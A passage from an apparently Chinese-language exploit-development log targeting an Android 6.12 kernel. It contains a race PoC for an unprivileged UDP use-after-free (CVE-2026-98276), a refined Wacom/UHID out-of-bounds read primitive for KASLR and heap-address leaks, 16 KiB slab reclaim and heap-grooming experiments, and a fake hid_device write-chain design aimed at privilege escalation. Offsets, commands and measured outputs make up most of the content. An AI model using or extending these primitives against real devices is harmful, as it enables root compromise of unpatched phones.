没有可直接复现的 PoC。列为“代码可达、暂不可利用”的候选。

### 24.3 同批其它值得记录的项

| 项 | 版本 | 本机判定 |
|---|---|---|
| CVE-2026-99270 `reqsk_timer_handler` UAF | 6.12.117 | 迁移失败路径；`tcp_migrate_req=0`/无 BPF → 不可达 |
| `do_tcp_getsockopt(TCP_CC_INFO)` UAF | 6.12.115 | 需 BPF struct_ops 拥塞控制并并发 setsockopt；app 无 BPF → 不可达 |
| `do_tcp_getsockopt(TCP_CONGESTION)` UAF | 6.12.115 | 同上 |
| `do_pagemap_scan()` 未 pin mm_users | 6.12.117 | 即 99477 一类；PAGEMAP_SCAN ioctl 本机 EACCES，hugetlb 关闭 |
| `mm/mmu_gather` ≥4 GiB 范围截断 | 6.12.118 | `__tlb_adjust_range()` 在 6.12.58 不存在（后引入）；hugetlb/PT_RECLAIM 也关闭 → 不适用 |
| GUP-fast `nr_pages == 0` 越界写 | 6.12.118 | 代码存在；commit 只给出 OrangeFS 等调用者，未找到 app syscall 传 0 的入口 → 暂不可达 |
| MGLRU PUD/PMD 栈指针 | 6.12.118 | 需 khugepaged/PT_RECLAIM；本机 THP `[never]`、PT_RECLAIM 缺失 → 不适用 |
| futex `FUT_OFF_MMSHARED` mm 复用 | 6.12.115 | 唤醒错投，非内存安全 |
| signalfd 强制致命信号 | 6.12.117 | 需 io_uring 路径；本机 io_uring 被 seccomp 阻断 |
| f2fs 压缩 truncate/writeback 竞态 | 6.12.117 | `f2fs_bug_on()` → BUG/panic，仅 DoS，不是写原语 |
| Wacom bamboo/intuos pad UAF | 6.12.117 | 即 99489/99490，已有 shell+uhid 路线；本轮未重测 |
| `mm/filemap: finish fault cleanup...` | 6.12.118 | 即 99730 修复（`8500faaa`），确认仍缺失；22.12 结论不变 |

### 24.4 本轮结论与下一步

1. 99676 从 app 出发为阴性：写侧 relaxed refcount_set 全部被
   `CONFIG_SYN_COOKIES=n`、服务端 TFO 位、`tcp_migrate_req=0`、BPF/
   netns 权限关闭（第 23 节）。
2. 99288 同族且修复缺失，但唯一已证崩溃依赖 syncookie；app 可达的
   child/TIME_WAIT unhashed 窗口没有可复现 PoC。
3. 6.12.115–118 的 mm/fs 侧候选均受配置（hugetlb/PT_RECLAIM/THP）、
   入口（PAGEMAP_SCAN EACCES、io_uring seccomp、无 BPF）或性质
   （DoS/唤醒错投）限制，没有新的 app 可达写原语。
4. 需要 root 的正向对照（重启后 root 丢失，见 23.5）：
   - `sysctl net.ipv4.tcp_migrate_req=1`、`net.ipv4.tcp_fastopen=3`，
     重跑 `reach/tcp_99676` 风暴与 `reach/tcp_migrate_probe`，并开
     kprobe 观察迁移/未 hash 窗口；此时 99676 的写侧 release 路径和
     99288 的 unhashed 复核才真正进入可测状态；
   - 若做 99730，用 ramfs/simple inode 或内核侧延迟验证
     `filemap_invalidate_unlock_shared()` 落在 freed mapping 的情形。

## 25. CVE-2026-98276：无特权 UDP 丢失更新 → 立即释放 UAF（2026-11-23）

### 25.1 漏洞与修复

- 修复：上游 `9ed55f3dbef4`（stable `17b2a1eb97fd`），2026-09-15，
  CVE 发布 2026-10-06。
- 根因：`sock_gettstamp()` 在未持有 socket 锁时调用
  `sock_enable_timestamp()`，后者用 `__set_bit()`/`__clear_bit()`
  做非原子读改写 `sk->sk_flags`。UDP `bind()` 在
  `udp_lib_get_port()` 里同样非原子地置 `SOCK_RCU_FREE` 并随即
  `sk_add_node_rcu()`。两线程交错时，`SIOCGSTAMPNS_NEW` 的旧值
  写回会清掉 `SOCK_RCU_FREE`：
  - socket 已在 UDP hash 中，但 `sk_destruct()` 不再走 RCU 延迟；
  - close 立即 `kmem_cache_free()`，而接收路径
    `__udp4_lib_lookup_skb()` 只拿 RCU 指针、不取引用，
    `udp_queue_rcv_one_skb()` 继续使用该指针 → UAF。
- 修复把置位包进 `if (!sock_flag(sk, SOCK_TIMESTAMP)) { lock_sock();
  sock_enable_timestamp(); release_sock(); }`。

### 25.2 本机修复确认缺失

6.12.58 源码 `sock_gettstamp()` 仍是无锁
`sock_enable_timestamp(sk, SOCK_TIMESTAMP)`。

运行内核行为核对（kprobe + function 级时序，root 仅用于观测）：

- `p:sg2 sock_gettstamp` / `r:sgr2 sock_gettstamp`，PID 过滤：
  4 次 `SIOCGSTAMPNS_NEW` 均记录到 entry/exit，耗时 4–5µs；
- `p:lk2 lock_sock_nested` / `p:rl2 release_sock` 同 PID 过滤，
  trace 中在 `sock_gettstamp` 窗口内 **0 次**；
- 若已打修复，首次 ioctl（`SOCK_TIMESTAMP` 未置位）必然出现
  `lock_sock_nested`/`release_sock`。因此判定 **未打**。

### 25.3 竞争 PoC 与命中率

竞争程序：
`<workspace>/reach/udp_rcu_race.c`
及带发包的 `udp_rcu_uaf.c`。

- 每对线程：A `bind(127.0.0.1:0)`，B `ioctl(fd,
  SIOCGSTAMPNS_NEW)`，不同 CPU 上同时发起，B 的延迟随机
  0–12µs 扫描 `udp_lib_get_port()` 内的置位时刻。
- oracle：kprobe `udp_destroy_sock` 读 `sk_flags`（`+0x60(%x0)`），
  filter `flags == 0x180`。正常绑定后关闭是 `0x800180`
  （bit23 `SOCK_RCU_FREE` + bit7 `SOCK_TIMESTAMP` + bit8
  `SOCK_ZAPPED`），丢失更新后是 **0x180**。
- 实测（app `u0_a301`，无特权）：
  - 4 对线程、60s：6,107,860 次尝试，**3226 次命中**（约 1/1900）；
  - 2 对线程 + 每轮向绑定端口发 8 个 UDP 包、60s：
    3,898,719 次尝试、**1503 次命中**、5,693,480 个包；
  - bind 失败 0，发包错误 0。

### 25.4 UAF 使用确认

在 `ipv4_pktinfo_prepare` 入口读取 `skc_refcnt`（`+0x80(%x0)`），
filter `rc == 0`：

- 30s 发包竞争：**6270 条** `ipv4_pktinfo_prepare` 在
  `sk_refcnt == 0`（已释放）时被调用；`kprobe_profile` 命中
  36,299 次（trace buffer 只保留了前 6270 条）；
- 无 oops/WARN（`panic_on_oops=0` 下运行），符合 KASAN 关闭时
  释放槽位仍映射、读不 fault 的预期。

后续路径不只读：`__udp_enqueue_schedule_skb()` 会对该 sk 做
`sk_rmem_alloc`/`sk_forward_alloc` 记账、`__skb_queue_tail()` 写
`sk_receive_queue`、并调用 `sk->sk_data_ready(sk)`；即 UAF 包含
对已释放对象的写。

### 25.5 回收/利用面评估

- UDP sock cache 是**专用、不可合并**：
  `/sys/kernel/slab/UDP/aliases = 0`，`object_size=1216`，
  `26 obj/order-3`，`align=64`；
  `CONFIG_SLAB_MERGE_DEFAULT` 未设置，`CONFIG_SLAB_FREELIST_HARDENED=y`、
  `CONFIG_SLAB_FREELIST_RANDOM=y`、`CONFIG_SLAB_BUCKETS=y`。
- freelist 指针位于对象中点 `ALIGN_DOWN(1216/2, 8) = 0x260`，
  恰好是 `struct sock.sk_peer_lock`；接收路径写的字段
  `sk_receive_queue 0xA8`、`sk_data_ready 0x108`、
  `sk_forward_alloc 0x164`、`sk_rmem_alloc`（`sk_backlog` 内）
  都不触及 0x260，因此不会直接破坏 SLUB freelist 元数据。
- 同 cache 回收只能来自新建 UDP socket（内核初始化字段），
  无法用 `msg_msg`/pipe 等受控对象占位；cross-cache 需要整页
  释放再分配，时间尺度远大于“free → 接收路径首次使用”的
  纳秒级窗口。
- 可观察到的现实影响：
  1. 若释放槽位在接收路径写入前被新 UDP socket 回收，包会被
     投递到新 socket（跨 socket 注入/混淆代理风险）；
  2. 若没被回收，写入落在 free 对象内部，下一次分配会重新
     初始化这些字段，不触发 allocator 检查；
  3. `sk_data_ready` 仍是有效函数指针（旧值或新 socket 的值），
     没有直接控制流劫持。

### 25.6 结论

- CVE-2026-98276 在本机**未修复**，且从普通 app（无任何特权）
  可稳定赢下丢失更新（1/1900），并已用 `sk_refcnt == 0` 的
  kprobe 证实接收路径确实使用了已释放 socket。这是本轮唯一
  确认的**无特权 UAF 使用**。
- 但专用 slab + freelist hardening 使受控回收不可行；UAF 写
  不触及 allocator 元数据，未形成可用的写原语或提权链。
- 测试身份：app uid 10301；root 仅用于 kprobe/观测，未用 root
  改变任何被触发路径的配置（`tcp_migrate_req=0`、
  `tcp_fastopen=1` 均为设备默认）。
- 若继续这条线，值得尝试的方向：
  1. 跨 socket 投递的利用：让释放槽位被其它进程（如 netd 的
     UDP 解析 socket）回收，借此注入数据（混淆代理），而非内核
     内存破坏；
  2. 寻找同一丢失更新对其它 `sk_flags` 位（`SOCK_DEAD` 等）的
     影响，看能否破坏 teardown 不变量；
  3. 转向 6.12.115–118 的其它候选项（futex private hash UAF
     CVE-2026-98788、rmap barrier CVE-2026-98507 等）。

## 26. 98499 读原语完善：同 anchor 多字读与可用性（2026-11-23）

### 26.1 旧实现的缺陷

原 `leak_word(index)` 每次读取都新建一个 anchor（`leak_descriptor(index)`），
`leak_u64` 再用两个**不同 anchor** 读 index/index+1 拼 64 位。实测同一 index
在不同 anchor 上的刷新值不固定：

| 运行 | index 1096 low32 | index 1097 high32 |
|---|---|---|
| 1 | 0x2de11178 | 0xffffff88 |
| 2 | 0x8b7b9178 | 0xffffff89 |
| 3 | 0x8b7b9178 | 0xffffff88 |
| 4 | 0x2e2c1178 | 0xffffff88 |
| 5 | 0x2de11178 | 0xffffff88 |
| 6 | 0x2c42d178 | 0xffffff88 |

`waitq.head.next = uhid + 0x1178`，所以 low32 直接反映 anchor 基址
`U` 的低位：**U 每次不同**（16 KiB 对齐，0xffffff88/89 两个 4 GiB 区间内）。
因此：

- 文本指针（如 2288 的 `worker.func`）在每个 anchor 上值相同，
  两 anchor 拼接碰巧成立（旧 KASLR leak 能用的原因）；
- 堆指针（自指针、`waitq.next`、对象内链表）来自不同 anchor 时
  高低半属于不同对象，拼接结果是错的。

### 26.2 新实现：同一 anchor 多报告读

驱动在笔离开感应（InRange=0）时，于 `wacom_wac_pen_event()` 末尾清
`serial[0]/tool[0]/id[0]`，从而重新放开 `wacom_wac_pen_serial_enforce()`
的读取条件。据此把描述符扩展为**多报告 ID**：报告 `r` 对应
`indices[r-1]`，每个报告各有一个 `usage_min=0x100` 的 ToolSerial
字段；同一 anchor 内依次：

1. 发 InRange=1 报告 → 读 `MSC_SERIAL`（或心跳判零）；
2. 发 InRange=0 复位报告 → 清 `serial[0]`，drain 25ms；
3. 发下一个报告 ID → 同一个 `U` 上的下一个字。

新增命令（`<workspace>/wacom_lpe`）：

| 命令 | 作用 |
|---|---|
| `base` | 同 anchor 读 1096/1097，得 `waitq.next = U+0x1178` 与 `U` |
| `read32 <off>` | 读 `U+off` 的 32 位字（off 以 anchor 为基准） |
| `read64 <off>` | 同 anchor 读 off/off+4 拼 64 位 |
| `dump <start> <count>` | 一次 anchor 扫多个字，输出绝对地址 |
| `scanw <start> <count>` | 同上，不输出基址推导 |
| `leakm <index>` | 同 anchor 64 位读（对比旧 `leak64`） |
| `events <index>` | 调试：打印一次读取产生的全部 evdev 事件 |
| `neigh <n>` | 创建 n 个相邻 UHID 设备，检查窗口内是否可达 |

零值处理：`serial[0]==0` 时驱动不发 `MSC_SERIAL`（报告被
`insert && !flush` 排队），因此单次读取会静默超时。实现用同 anchor 的
已知非零“心跳”报告（worker 指针索引）确认 anchor 仍工作，再重试一次
目标报告；两次静默才判 0。`read_serial_or_zero` 也会在读到 EV_SYN 时
返回 0。

### 26.3 实测

```
base:  uhid=0xffffff8832a64000  waitq_next=0xffffff8832a65178 aligned=true
base:  uhid=0xffffff882df04000  waitq_next=0xffffff882df05178 aligned=true
read64 0x2418 -> 0xffffffe8f3ca55a4
leakm 2288    -> 0xffffffe8f3ca55a4
leak64 2288   -> slide=0x2872e00000（link 0xffffffc080ea55a4）
```

`dump 1090 12`（同一 anchor）：

```
index=1096 off=0x1178 word=0x32a65178   (U+0x1178 低半)
index=1097 off=0x117c word=0xffffff88
index=1098 off=0x1180 word=0x32a65178   (waitq.prev，同为 &head)
index=1099 off=0x1184 word=0xffffff88
index=1100 off=0x1188 word=0x00000000
index=1101 off=0x118c word=0x00000102
```

`dump 2280 20`：0x2408/0x2410 是对象内自指针（值 = U+offset），
0x2418 是 `worker.func`（KASLR），0x2420 之后为相邻内存。

### 26.4 窗口边界：HID_MAX_USAGES = 12288

描述符的 `usage_max = 0x100 + index - 1`，但 HID 解析器的
`HID_MAX_USAGES=12288` 是硬上限，实测：

| index | offset | 结果 |
|---:|---:|---|
| 12266 | 0xC000 | 可读，word=0xfff8080f |
| 12282 | 0xC040 | 可读，word=0 |
| 12287 | 0xC054 | 可读，word=0 |
| 12288 | 0xC058 | 描述符解析失败（无 evdev 节点） |
| 12330 | 0xC100 | 同上 |

因此真实窗口是 **`U+0x5C .. U+0xC054`（约 48 KiB，3 个 16 KiB 槽）**，
不是按 usage 位宽推算的 261 KiB。偏移 0x8000/0xB000/0xC000 读到的是
真实相邻内存内容（例如 0x00c96130、0x6d616320、0xfff8080f），
说明窗口确实跨越 anchor 的 slab 进入其它分配。

### 26.5 邻居对象可达性（关键）

`neigh 8`：先建 anchor，再建立 8 个 UHID 设备（同 kmalloc-16k 路径）。
结果 anchor `U=0xffffff8830fa0000`：

```
k=1 base=0xffffff8830fa4000
    waitq=0x30fa5178  self=0x30fa6408
    hid=0xffffff8abe744000
    waitq_self=true self_self=true
```

即：同 slab 的第二个对象（16 KiB 槽）就在 `U+0x4000`，窗口能读到它的
`waitq.head.next = B+0x1178`、对象内自指针 `B+0x2408`，以及
`uhid->hid`（`hid_device *`，0xffffff8abe744000）。k=2 的 `hid_ptr`
是文本指针 0xffffffe8f41c20f8 的误判（只看高 16 位不够，堆指针的高
字节是 0xffffff88..8a，文本是 0xffffffe8）。

这证明：**98499 读不仅能读 anchor 自身，还能在同一次读取中泄漏同一
slab 及相邻 slab 中其它内核对象的基址和指针字段**，且这些对象的绝对
地址可由同一个 `U` 推出。

### 26.6 可用性与限制

**可用**

1. 同 anchor 32/64 位读一致，`U` 可自洽推出（1096/1097），
   每个字都有绝对地址；
2. KASLR：`read64 0x2418` → `worker.func` → slide（本次 boot
   0x2872e00000，与旧文本 leak 一致）；
3. 堆地址：`U`、同 slab 邻居基址、邻居 `hid_device *`、
   对象内自指针；
4. 窗口约 48 KiB，覆盖 anchor 后 3 个 16 KiB 槽；同 cache 的
   连续分配（anchor + 邻居）稳定落在 `U+0x4000`；
5. 零值可判定（心跳+重试），复位由 InRange=0 驱动完成。

**限制**

1. 不是全局任意地址读：目标必须落在 `[U+0x5C, U+0xC054]`；
   窗口基址 `U` 由分配决定，无法直接指向任意内核地址；
2. 4 字节对齐，无字节粒度；读操作是直接映射内的 32 位 load
   （目标需已映射，窗口跨出 RAM 空洞时可能 fault）；
3. 每个 anchor 的 `U` 不同，绝对寻址必须在同一 anchor 内先读
   1096/1097；
4. 每次读有 UHID/evdev 设备生命周期与 25ms 复位开销；20 字 dump
   约 3.9s，零值较多的扫描更慢；
5. 99489 的 `driver_data=target-0x2e0` 是任意地址 32 位 load，但
   仅能通过 PEN/TOUCH/DIRECT 三个位观测（每字节 bit 0/1/4），
   不是全字读，不能替代上述窗口读。

### 26.7 对利用链的意义

- 99490 fake 设计需要 `F`（被释放 `hid_device` / kmalloc-8k 槽）
  与 anchor 缓冲 `U` 的地址：新读可直接从同一 anchor 得到 `U`，
  并通过窗口读同 slab 邻居的 `hid` 指针来定位/校验 8k 对象；
- 若要读窗口外的目标，需要用堆布局把目标对象排到 `U` 之后
  48 KiB 内（同 cache 连续分配已验证可行，跨 cache 需要页级
  grooming）；
- 后续可优化的方向：零值读取的 flush 判定（省 200ms 超时）、
  一次 anchor 64 报告的上限利用、把 `neigh` 扩成通用“窗口写地址
  扫描器”（按 16 KiB 槽检查自指针/指针字段）。

### 26.8 续测：地面真值与窗口/回收实验（2026-11-23）

**基址地面真值**

用 tracefs kmem（rss_stat trigger + raw ring）记录 anchor 的
`uhid_device` 分配（req=9248，alloc=16384），与窗口读的 `U` 对比：

```
read U=0xffffff8aa2730000
traced req=9248 ptr=0xffffff8aa2730000
U_matches_traced_9248=true
```

连续 6 次 `verify`，`U` 每次都精确命中 tracefs 的 req=9248 分配；
同一状态下 `U` 还会跨运行复用（如 0xffffff8831b3c000）。基址推导
与 `waitq.next = U+0x1178` 的公式得到地面真值确认。

**窗口边界**

见 26.4：index 12287（off 0xC054）可读，12288 失败；真实窗口
48 KiB。

**窗口覆盖其它对象：概率性**

- `neigh 8`：一次命中同 slab 的第二个 UHID 设备（`U+0x4000`），
  读到其 waitq 自指针、`+0x2408` 自指针和 `hid=0xffffff8abe744000`；
  后续多次运行未再命中。
- `mpscan 16`（一次建 16 个 anchor）：一次出现 `U` 相差 0xC000 的
  一对（`0xffffff8a79380000`/`0xffffff8a7938c000`），高者的 `hid`
  指针在窗口内；另 6 次最小间距都大于 0xC000。
- `pairscan` 两两创建：两个 anchor 稳定相距几十 MB（不同 slab/
  CPU），从未落在 0x4000。
- 结论：窗口能读“恰好落在 U 后 48 KiB 的对象”，但顺序分配
  不能稳定把对象放进去；16K 分配受 UHID 工作队列所在 CPU 的
  per-CPU freelist 影响。

**16 KiB 回收（成功）**

`reclaim16`：记录受害 `uhid_device`（req=9248, ptr=0xffffff88337c0000,
cpu0），销毁后喷 48 个 socketpair × 23 个 9 KB AF_UNIX 数据报
（skb data 分配 req=16384）：

```
kfree victim: cpu=0 site=0xffffffe8f3ca4830
REUSED victim ptr: req=16384 alloc=16384 cpu=0 site=0xffffffe8f2f42bc0
16k allocations in window: 1348
```

即同 CPU 上 skb data **精确复用被释放的 uhid_device 16K 槽**；
受控数据（数据报 payload）可以放进该槽。注意分配请求是 16384
（整 16K），payload 从对象 +64（NET_SKB_PAD）开始。

**端到端窗口回收（未命中）**

`hook 6`：每次建 anchor + 8 个邻居，检查 `U+0x4000/0x8000` 的
waitq 自指针；命中则销毁邻居、全 CPU 喷 16K 标记数据、从窗口
读 `slot+0x40` 的标记。6 次尝试 `found_slots=[]`（当前分配状态下
锚点后的槽不是 UHID 设备），未进入回收/标记阶段。

结论：16K 回收与受控数据读本身成立，但“让目标槽位于 anchor 窗口”
依赖堆布局；需要更强的堆 groom（例如先占满/释放特定 slab，或
在 UHID 工作队列所在 CPU 上分配）才能稳定复现端到端的
“窗口内受控对象”。

**多 anchor 连续 open 与端到端受控标记读（multiopen）**

`uhid_device`（16K）在 `open("/dev/uhid")` 时分配（`uhid_char_open`
的 `kzalloc`）。先连续 open K 个 fd，再逐个 CREATE2 多报告 anchor：

- K=32 的一次运行出现了同 slab 对：
  `low[12]=0xffffff8a8a5ac000`、`high[25]=0xffffff8a8a5b0000`
  （delta=0x4000）。从低者窗口读高者：

```
waitq=0x8a5b1178(true)  self=0x8a5b2408(true)
hid=0xffffff8a49462000
marker=0x44332211(true)
```

  `marker` 是发送给高者 UHID 设备的报告数据（其 `input_buf` 在
  对象+0x56，窗口在 +0x40 读到 payload[2..6]），即**跨对象、受控
  数据、绝对地址的窗口读**完整成立。
- 复现性差：随后 3 次 K=32 与 1 次 K=64 均无 delta=0x4000 的对；
  kmalloc-16k 的 partial list 在当前繁忙系统上是碎片化的，连续
  open 大多从不同 slab 取对象。同 slab 对是低概率事件（本轮约
  1/5）。

结合 16K 回收实验：若能拿到同 slab 对，低者窗口可读高者；高者
可被销毁并用同 CPU 的 16K skb data 精确回收（reclaim16 已验证），
之后窗口即可读受控数据。**当前唯一不稳定环节是“让目标对象进入
窗口”的堆布局**，不是读机制本身。

**重试与预 groom 的最终结果（mohook）**

`mohook 32 0 0 8`（每轮连续 open 32 个 /dev/uhid、创建多报告
anchor、找 delta=0x4000 对；共 8 轮）以及预分配 groom
（pre=64/128/256，keep/close 两种）全部 **no pair**。

结合此前的命中（neigh 的 U+0x4000、mpscan 的 0xC000、multiopen 32
的一次同 slab 对），结论是：

- 读取机制、基址推导、同 anchor 多字读、16K 槽回收本身都已验证；
- 同 slab 对/窗口内目标对象的出现依赖 kmalloc-16k 的 slab 状态，
  在当前繁忙系统上是低概率且不可用简单 open/close groom 稳定
  复现的；
- 端到端“窗口内受控回收数据读”只在抓到对的那一次成立
  （multiopen 32 的 marker=0x44332211），之后 8 轮 32-anchor 与
  预 groom 均未再出现。

因此这条读原语的**可靠部分**（KASLR、anchor 基址 U、自身窗口字段）
可直接用于利用链；**窗口内目标对象读取**需要更强/不同的堆布局
控制（例如按 slab/CPU 精准分配），否则在本机不具备稳定复现条件。

## 27. 参考 MIT PoC 与 KASLR API 优化（2026-11-23）

### 27.1 参考实现（MIT，仅事实来源）

`woshigenm/CVE-2026-98499`（MIT）的 PoC 用同一描述符结构，索引：

| index | 地址 | 用途 |
|---:|---|---|
| 1096/1097 | uhid+0x1178 | `waitq.head.next` → 堆基址 |
| 2288/2289 | uhid+0x2418 | `worker.func` → KASLR |

校验：两个指针 canonical（`v >> 48 == 0xffff`）、slide 2 MB 对齐。
其 `LINKED_UHID_ADD_WORKER` 为 0xffffffc080ea4a74（其测试构建）；
本机 g142 profile 的同一偏移是 cfi_jt 指针，链接地址
0xffffffc080ea55a4。

注意：该 PoC 对四个字分别新建 anchor；堆指针高低半可能来自不同
`uhid_device`。文本指针值固定，所以 slide 不受影响；堆基址则可能
在 `U` 变化时拼错（PoC 的“page-aligned”只是打印文本，没有实际
校验低 12 位）。

### 27.2 本项目的优化

1. **同 anchor 多报告读**：一个 anchor 的多个报告 ID 分别对应
   堆/文本索引，四字同源；`kaslr_slide()` 返回
   `(slide, uhid_base, worker)`；
2. **校验**：堆指针 canonical 且低 12 位 0x178、基址页对齐、
   文本指针 canonical、slide 2 MB 对齐且非零；失败自动最多 8 次
   重试；
3. **窗口上限修正**：`HID_MAX_USAGES=12288`，index ≤12287
   （offset ≤0xC054），不是 16 位 usage 推算的 261 KiB；
4. **零值判定**：同 anchor 心跳报告 + 重试。

实测（本机当前 boot）：

```
worker=0xffffffe8f3ca55a4 uhid=0xffffff88e4d44000 slide=0x2872e00000
[OK: canonical, page-aligned, 2MB slide]
```

连续 3 次 `kaslr` 的 slide 均为 0x2872e00000；`uhid` 每次 anchor
不同（16 KiB 对齐），符合预期。

### 27.3 私有仓库

只含读原语的干净室工程已提交到私有仓库（master，commit 32f30f2）：

- `https://github.com/ek/wacom-98499-read`（PRIVATE）
- 内容：`src/{uhid,hid,evdev,trace,leak,main}.rs`、README、
  Cargo 清单；不含 99490 写阶段（`fake.rs`/stage 命令）。
- 命令：`selftest`、`probe`、`leak`、`leak64`、`leakm`、`base`、
  `read32`、`read64`、`dump`、`scanw`、`events`、`kaslr`、
  `verify`、`hexdesc`。
- 其它链可直接调用 `leak::kaslr_slide(link)` 或使用
  `LINKED_WORKER_CFI_JT_G142` 常量；不同构建用 `kaslr <link>`
  覆盖链接地址。

## 28. Wacom 读/写组合分析：98499/99489 读 + 99490 写（2026-11-23）

### 28.1 编号澄清

- CVE-2026-98489 = `net: atl1c` soft lockup；CVE-2026-98490 =
  openvswitch conntrack helper UAF —— 都不是 Wacom。
- 本报告里的 Wacom 组合是：
  - **读**：CVE-2026-98499（`wacom_wac_pen_serial_enforce()` OOB read，
    本次优化的 4 字节/多字读原语），以及 CVE-2026-99489（sibling
    生命周期 UAF 的 3 位读 oracle）；
  - **写**：CVE-2026-99490（`wacom_bamboo_pad_pen_event()` 无锁使用
    `shared->pen`，与其移除清理竞态 → fake `hid_device` 的
    `hid_process_report()` memcpy 写）。

### 28.2 两个读原语的能力

**98499 OOB read（已完善并私有化）**

- 同一 anchor 多报告读；读地址 `U+0x58+4*index`，index ≤12287
  （窗口约 48 KiB）；
- 1096/1097 → `waitq.next`（`U+0x1178`）→ anchor 基址 `U`；
- 2288/2289 → `worker.func`（`U+0x2418`）→ KASLR slide；
- 校验 canonical/页对齐/2MB；零值心跳；
- **限制**：不能读 `U+0x48`（`uhid->hid` 指针在窗口之前）；不是全局
  任意地址读，窗口外目标依赖堆布局。

**99489 sibling 读 oracle**

- `wacom_remove_shared_data()` 不清理 `data->dev`，新 sibling probe 时
  `wacom_are_sibling()` 读 `sibling->driver_data`，再读
  `driver_data+0x2e0` 的 `device_type`；
- 把 `driver_data` 设成 `target-0x2e0` 即可对任意地址做 32 位 load，
  但只能通过 PEN/TOUCH/DIRECT 三个位（载入低字节的 bit 0/1/4）观测
  结果；
- **不是全字读**，无法恢复 8K 堆指针 `F`；且 99489 修复会彻底移除
  `data->dev`，打补丁后 oracle 消失。

### 28.3 99490 写原语的要求与机制

**要求**

1. `F`：被释放的 pen `hid_device` 地址（kmalloc-8k，req 7856）；
2. `U`：anchor 的 `input_buf` 基址，用于放 fake `report_enum`/
   `hid_report`/`hid_field`/`hid_ll_driver`；
3. 8K 槽回收：AF_UNIX 数据报 skb data（7800 字节、同 CPU/call site）
   已验证可命中 `F`；
4. 触发：pad 事件在 `shared->pen` 被置空/释放的竞态窗口中加载该指针，
   随后 `hid_input_report(stale)`。

**机制**

```
wacom_bamboo_pad_pen_event()
  hid_input_report(shared->pen, ...)          // 无锁读 shared->pen
    __hid_input_report()
      down_trylock(&hid->driver_input_lock)
      hid_report_raw_event()
        report = hid_get_report(report_enum, data)
        hid_process_report()
          hid_input_fetch_field()  memset(new_value); extract
          hid_input_var_field()/array_field()
            memcpy(field->value, field->new_value, count*4)
      up(&hid->driver_input_lock)
```

fake `hid_device` 的关键偏移见 DESIGN.md（report_enum 0x50、
driver_input_lock 0x18b8 的 semaphore 自指针 F+0x18c0、driver 0x1c60=0、
ll_driver 0x1c70、claimed 0x1ce8=0、debug 0x1e48=0、debug_list
0x1e68 自指针），fake report/field 放在 `U+0x56` 起的 anchor 输入缓冲。

**已知阻塞**

- 确定性路线（99489 配对 → 销毁新 pen → 回收 F → 触发）失败：`wacom_remove_shared_data()`
  在移除时把 `shared->pen/touch` 清空（`str xzr`），触发时 kprobe 看到
  `__hid_input_report(hid=0x0)`，指针无法保持悬空；
- 只剩原始的两指令级竞态：pad 事件加载 `shared->pen` 与移除清理之间；
  此前测试未命中；
- 修复（上游）给 pen/touch 加 `__rcu`、读者 `rcu_read_lock`+
  `rcu_dereference`、写者 `rcu_assign_pointer`，即确认了这是无锁读与
  清理的竞态。

### 28.4 地址/数据来源矩阵

| 需要 | 来源 | 状态 |
|---|---|---|
| KASLR slide | 98499 `kaslr_slide()`（0x2418） | 可靠 |
| anchor 基址 `U` | 98499 `anchor_base()`（1096/1097） | 可靠 |
| fake report/field/ll_driver | anchor `input_buf`（`U+0x50/0x56`，UHID_INPUT2） | 可控 |
| `F`（8K hid_device） | tracefs kmem req=7856（shell `readtracefs`） | 可用（DESIGN 已验证） |
| `F` 由 98499 读 | `uhid->hid` 在 `U+0x48`，窗口从 0x5C 起 | **不可行** |
| `F` 由 99489 读 | 每字节仅 3 位观测 | **不可行** |
| 8K 槽回收 | AF_UNIX skb data 7800B | 已验证 |
| 触发窗口 | pad 事件 vs `shared->pen` 清理 | **未解决（窄竞态）** |

### 28.5 结论

- **地址/伪造数据不是瓶颈**：98499 提供 slide 和 `U`（可信、同 anchor、
  带校验），`F` 可由 tracefs 的 8K 分配记录获得，fake 布局与 8K 回收
  已验证。
- **真正的瓶颈是 99490 的触发**：确定性路线被驱动的清理逻辑否定，只剩
  pad 事件无锁加载 `shared->pen` 与置空/释放之间的窄竞态。
- 99489 的读 oracle 只是 3 位/字节的任意地址探测，不能提供 `F` 或
  全字读；且修复后会消失，不能作为写链的地址来源。
- 同一 Wacom 家族里，`shared->touch_input` **不在清理函数中被置空**
  （见 12.3），这正是 99491 能形成确定性写原语的原因；99490 是
  竞态型备选，现有完整 LPE 仍是 99491。

### 28.6 若继续 99490，可做的下一步

1. kprobe `wacom_bamboo_pad_pen_event` 的 `shared->pen` 加载与
   `wacom_remove_shared_data()` 的置空/释放，测实际窗口长度与 CPU
   时序；
2. 找 pad 报告路径中“加载指针 → hid_input_report”之间更长的间隙
   （例如中间插入可阻塞的分配/缺页），把两指令窗口放大；
3. 若能放大窗口：用 98499 得 `U`/slide、tracefs 得 `F`、8K skb 回收
   fake `hid_device`、anchor 缓冲放 fake report/field，按 DESIGN 的
   memcpy 写验证良性目标；
4. 否则保留 99491 的 `touch_input` 路线作为写原语，99490 仅作研究
   备选。

## 29. 99490 续研：mode-change work 的更宽触发面（2026-11-23）

### 29.1 动机

`wacom_bamboo_pad_pen_event()` 里 `shared->pen` 的读取是
`hid_input_report()` 的实参，加载→调用只有几条指令，竞态窗口极小
（28.3 已述）。上游 99490 修复描述还提到 `wacom_mode_change_work()`
无锁使用 `shared->pen/touch`，且注明这是 pre-existing 问题。该 work
的路径长得多：

```c
if (shared->pen) {
    wacom1 = hid_get_drvdata(shared->pen);
    wacom_release_resources(wacom1);
    hid_hw_stop(wacom1->hdev);
    wacom1->wacom_wac.has_mode_change = true;
    ...
    wacom_parse_and_register(wacom1, false);
}
```

### 29.2 触发条件（已在本机打通）

- pad 报告里加入 `WACOM_HID_WD_MODE_CHANGE`（0xff0d0980）；该 field 的
  physical 必须是 `HID_DG_TABLETFUNCTIONKEY`（0x0d0039）——否则
  `WACOM_PAD_FIELD()` 不成立，usage 会被分派给 finger/pen；
- 设备 `features.type` 必须是 `HID_GENERIC`（`wacom_wac_event()` 开头
  直接过滤）；Bamboo 专用 PID（0x318）走 type-specific irq，不触发；
- 用 generic PID（0x2500 pad / 0x2501 pen）与相同 phys 让 sibling
  配对：pen（PEN|DIRECT）与 pad（TOUCH|DIRECT）满足
  `wacom_are_sibling()`，`shared->pen` 指向 pen；
- mode-change bit 在 32 字节报告的 `data[31]` bit2；值与
  `is_direct_mode` 不同即 `schedule_work(&wacom->mode_change_work)`。

### 29.3 kprobe 实测

```
kworker/7:2  wacom_mode_change_work  t=5326.766062
kworker/7:2  hid_hw_stop             t=5326.766958   (+0.90 ms)
kworker/7:2  hid_hw_stop             t=5326.768524   (+2.46 ms)
